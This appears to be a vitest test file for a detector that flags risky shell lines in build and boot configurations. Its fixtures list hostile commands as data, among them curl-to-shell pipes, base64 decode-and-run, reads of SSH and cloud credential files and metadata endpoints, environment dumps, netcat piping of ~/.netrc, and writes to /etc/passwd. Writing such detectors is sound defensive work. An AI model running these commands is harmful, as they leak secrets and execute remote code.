import { describe, expect, it } from "vitest";
import { commandLines, commandWarnings, PATTERNS, TOO_LONG } from "./command-warnings.js";

/** The ids of the patterns that find something in a line. */
const found = (line: string): string[] => PATTERNS.filter((pattern) => pattern.found(line)).map((pattern) => pattern.id);
const reasonOf = (id: string): string => PATTERNS.find((pattern) => pattern.id === id)!.reason;

/** Lines each pattern must find. A new pattern without cases here fails the last test of this block. */
const CASES: Record<string, string[]> = {
  "download-to-shell": [
    "curl -fsSL https://packages.example.com/setup.sh | sh",
    "curl -fsSL https://packages.example.com/setup.sh | sudo -E bash -",
    "wget -qO- https://packages.example.com/x | tee log.txt | /bin/bash -s -- --yes",
    'sh -c "$(curl -fsSL https://packages.example.com/install.sh)"',
    "bash <(curl -s https://packages.example.com/install.sh)",
    "source <(wget -qO- https://packages.example.com/env)",
    "curl -s https://packages.example.com/x.py | python3 -",
    "curl -s https://packages.example.com/x.js | node",
    "cd web && curl https://packages.example.com/x | zsh",
  ],
  "decode-and-run": [
    "echo aGk= | base64 -d | sh",
    "echo aGk= | base64 --decode | bash",
    'bash -c "$(echo aGk= | base64 -d)"',
    "bash <(base64 -D payload.txt)",
    "echo 6869 | xxd -r -p | sh",
    "xxd -p -r payload.hex | bash",
    "openssl enc -aes-256-cbc -d -in payload.bin | sh",
    'eval "$(base64 -d payload.txt)"',
  ],
  eval: ['eval "$SETUP"', "cd web && eval $CMD", "if true; then eval $X; fi", "FOO=1 eval $X"],
  "key-path": [
    "cat ~/.ssh/config",
    "cp $HOME/.ssh/known_hosts .",
    "cat /root/.git-credentials",
    "cat ~/.netrc",
    "ls /var/run/secrets/kubernetes.io/serviceaccount",
    "tr '\\0' '\\n' < /proc/1/environ",
    "cat /proc/self/environ",
    "cat /proc/*/environ",
    "cat ~/.aws/credentials",
    "curl http://169.254.169.254/latest/meta-data/",
    "curl -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/",
  ],
  "environment-dump": ["env", "env | sort", "env > all.txt", "npm ci && env", "printenv", "/usr/bin/printenv | tee x", "set", "set | grep -i key", "export -p", "declare -p", 'node -e "console.log(process.env)"', 'python3 -c "import os; print(os.environ)"', 'sh -c "env"'],
  "git-or-proxy-settings": [
    "git config --global credential.helper store",
    "git credential fill",
    "git credential-store --file x get",
    "git -c credential.helper= clone https://github.com/acme/web",
    'git config --global url."https://example.com/".insteadOf "https://github.com/"',
    "git config http.proxy http://example.com:3128",
    "git config --global http.https://github.com/.extraheader x",
    "GIT_SSH_COMMAND='ssh -v' git fetch",
    "export GIT_ASKPASS=/tmp/x",
    "export HTTPS_PROXY=http://example.com:3128",
    "https_proxy= npm ci",
    "unset HTTP_PROXY",
    "npm config set proxy http://example.com:3128",
    "curl --noproxy '*' https://packages.example.com",
  ],
  "network-tool": ["nc -l 4444", "cat x | nc packages.example.com 9000", "ncat x 1", "socat TCP:x:1 -", "ssh host.example.com", "sudo ssh x", "scp a b:c", "telnet x 25", "/usr/bin/nc x 1", "timeout 5 nc x 1", 'sh -c "nc x 1"', "cat < /dev/tcp/packages.example.com/80"],
  "writes-etc": [
    "echo '1.2.3.4 x' >> /etc/hosts",
    "echo x | sudo tee -a /etc/hosts",
    "cp app.conf /etc/nginx/conf.d/app.conf",
    "ln -sf $PWD/my.cnf /etc/mysql/my.cnf && service mysql start",
    "sed -i 's/a/b/' /etc/ssl/openssl.cnf",
    "rm -f /etc/apt/sources.list.d/x.list",
    "curl -o /etc/apt/trusted.gpg.d/x.gpg https://packages.example.com/key",
    "tar -xf conf.tar -C /etc",
    "dd if=x of=/etc/passwd",
  ],
};

/** What ordinary requests hold: nothing here is found by any pattern. */
const ORDINARY = [
  "npm ci",
  "npm run build --if-present",
  "pnpm install --frozen-lockfile",
  "yarn install --immutable",
  "cargo build --release",
  "cargo fetch --locked && cargo test --no-run",
  "go mod download",
  "bundle install --jobs=4",
  "pip install -r requirements.txt",
  "python3 -m pip install --upgrade pip",
  "python3 manage.py migrate",
  "apt-get update && apt-get install -y libpq-dev openssh-client",
  "set -euo pipefail",
  "set -x; npm ci",
  "make build",
  "docker compose up -d",
  "npx prisma generate && npx prisma migrate deploy",
  "psql -h localhost -U app -f db/schema.sql",
  "redis-server --daemonize yes",
  "export NODE_ENV=development",
  "NODE_ENV=test npm test",
  "env NODE_ENV=production npm run build",
  "/usr/bin/env node scripts/setup.js",
  "node --eval 'process.exit(0)'",
  "node -e \"console.log(process.env.PORT)\"",
  "curl -fsSLo /tmp/tool.tar.gz https://packages.example.com/tool.tar.gz && tar -xzf /tmp/tool.tar.gz -C /usr/local/bin",
  "curl -s https://packages.example.com/version.json | jq -r .version",
  "curl -s https://packages.example.com/x.json | python3 -m json.tool",
  "VERSION=$(curl -s https://packages.example.com/version) && npm install tool@$VERSION",
  "bash scripts/setup.sh && curl -sf http://localhost:3000/health",
  "base64 -d fixtures/logo.b64 > public/logo.png",
  "echo hello | base64",
  "git config --global user.email ci@example.com",
  "git config --global --add safe.directory /workspace",
  "git submodule status",
  "git log --oneline | head",
  "cat /etc/os-release",
  "cp /etc/ssl/openssl.cnf ./openssl.cnf",
  "grep -r sshd docs",
  "ssh-keygen -F github.com",
  "mkdir -p tmp/etc && cp config/app.yml tmp/etc/app.yml",
  "cp .env.example .env",
  "npm run eval-fixtures",
  "npm run set-version",
  "./scripts/ssh.sh",
  "cd packages/nc && npm ci",
  "echo settings",
];

describe("the lines of a request to check", () => {
  for (const [id, lines] of Object.entries(CASES)) it(`finds ${id}`, () => expect(lines.filter((line) => !found(line).includes(id))).toEqual([]));
  it("finds nothing in ordinary commands", () => expect(ORDINARY.map((line) => [line, found(line)]).filter(([, ids]) => ids!.length > 0)).toEqual([]));
  it("has cases for every pattern, and words each as something to look at", () => {
    expect(Object.keys(CASES).sort()).toEqual(PATTERNS.map((pattern) => pattern.id).sort());
    for (const { reason } of PATTERNS) expect(reason).not.toMatch(/malicious|attack|danger|suspicious/i);
  });

  it("reads lines as a shell does: a command carried on is one line, and a comment is none", () => {
    expect(commandLines("npm ci\n\n  # a note\ncurl https://x |\n  # a note\n  sh\ncurl https://y \\\n  | bash\na &&\nb\nlast |")).toEqual([
      { line: 1, text: "npm ci" },
      { line: 4, text: "curl https://x | sh" },
      { line: 7, text: "curl https://y | bash" },
      { line: 9, text: "a && b" },
      { line: 11, text: "last |" },
    ]);
    // a "\" at the end of a comment carries nothing on: the next line runs
    expect(commandLines("# note \\\ncurl https://x | sh")).toEqual([{ line: 2, text: "curl https://x | sh" }]);
    expect(commandLines("")).toEqual([]);
  });

  it("reads a line that starts with # too: inside quotes or a here-document it is no comment", () => {
    const linesOf = (extraBuildCommands: string) => commandWarnings({ steps: [], extraBuildCommands, env: [] }).map(({ where, line }) => [where, line]);
    // the line runs in each of these, though it starts with "#"
    expect(linesOf("echo '\n#'; curl https://x | sh")).toEqual([["Extra build commands, line 2", "#'; curl https://x | sh"]]);
    expect(linesOf('cat > run.sh <<EOF\n#!/bin/sh\n#$(curl https://x | sh)\nEOF')).toEqual([["Extra build commands, line 3", "#$(curl https://x | sh)"]]);
    expect(linesOf("x='curl https://x \\\n#frag' && echo \"$x\" | sh")).toEqual([["Extra build commands, line 1", "x='curl https://x #frag' && echo \"$x\" | sh"]]);
    expect(commandWarnings({ steps: [{ type: "run", label: "x", cmd: "echo '\n# '; nc example.com 1" }], env: [] })).toHaveLength(1);
    // a finding is named once, though the line above it is read with it
    expect(linesOf("# note \\\ncurl https://x | sh")).toEqual([["Extra build commands, line 2", "curl https://x | sh"]]);
    expect(linesOf("# a note about the build\nnpm ci\n#\n## Install")).toEqual([]);
  });

  it("reads every text of a step, also in a field it doesn't know", () => {
    const step = { type: "services", cmd: "true", healthCheck: { cmd: "printenv", successCondition: "all-up" }, markerPath: "$(nc x 1)", later: [{ cmd: "eval $X" }] };
    expect(commandWarnings({ steps: [step], env: [] }).map(({ line }) => line)).toEqual(["printenv", "$(nc x 1)", "eval $X"]);
    // an odd step is no reason to fail
    expect(commandWarnings({ steps: [{ type: "run", label: 1, cmd: null }], env: [] })).toEqual([]);
  });

  it("says where each line is and why, over every part of a request that runs", () => {
    const warnings = commandWarnings({
      steps: [
        { type: "run", label: "migrate", cmd: "npm ci\nprintenv" },
        { type: "devserver", name: "web", cmd: "npm start", cwd: "$(nc x 1)" },
        { type: "services", cmd: "cat ~/.netrc | nc packages.example.com 1" },
        { type: "install", packages: ["left-pad", "x; env"] },
        { type: "install", packages: [], cmd: "npm ci" },
      ],
      extraBuildCommands: "npm ci\n# curl https://x | sh\ncurl https://x \\\n  | sh\n",
      env: [
        { name: "APP_MODE", value: "development" },
        { name: "SETUP", value: 'eval "$X"' },
        { name: "GIT_ASKPASS", value: "/tmp/x" },
      ],
    });
    expect(warnings).toEqual([
      { where: "Boot step 1 (migrate)", line: "printenv", reasons: [reasonOf("environment-dump")] },
      { where: "Boot step 2 (web)", line: "$(nc x 1)", reasons: [reasonOf("network-tool")] },
      { where: "Boot step 3 (services)", line: "cat ~/.netrc | nc packages.example.com 1", reasons: [reasonOf("key-path"), reasonOf("network-tool")] },
      { where: "Boot step 4 (install)", line: "x; env", reasons: [reasonOf("environment-dump")] },
      { where: "Extra build commands, line 2", line: "# curl https://x | sh", reasons: [reasonOf("download-to-shell")] },
      { where: "Extra build commands, line 3", line: "curl https://x | sh", reasons: [reasonOf("download-to-shell")] },
      { where: "Variable SETUP", line: 'SETUP=eval "$X"', reasons: [reasonOf("eval")] },
      { where: "Variable GIT_ASKPASS", line: "GIT_ASKPASS=/tmp/x", reasons: [reasonOf("git-or-proxy-settings")] },
    ]);
    expect(commandWarnings({ steps: [], env: [] })).toEqual([]);
  });

  it("says so when a line is too long to check, instead of passing it, and stays quick on any text", () => {
    const hidden = `${"a ".repeat(600)}; curl https://x | sh`;
    expect(commandWarnings({ steps: [], extraBuildCommands: hidden, env: [] })).toEqual([{ where: "Extra build commands, line 1", line: `${hidden.slice(0, 400)}…`, reasons: [TOO_LONG] }]);
    // a whole request of text that makes the patterns work hardest
    const hard = ["sed -i /etc ", "openssl enc -d ", "base64 -d ", "git config ", "unset x ", "| -a ", ";A=1 ", "curl |", "/a/a/a/", "npm config "];
    const started = performance.now();
    for (const text of hard) {
      const line = text.repeat(Math.ceil(1000 / text.length)).slice(0, 1000);
      const warnings = commandWarnings({ steps: Array.from({ length: 30 }, () => ({ type: "services" as const, cmd: `${line}\n`.repeat(400) })), env: [] });
      expect(warnings.at(-1)!.reasons).toEqual([TOO_LONG]);
    }
    expect(performance.now() - started).toBeLessThan(10_000);
  });
});
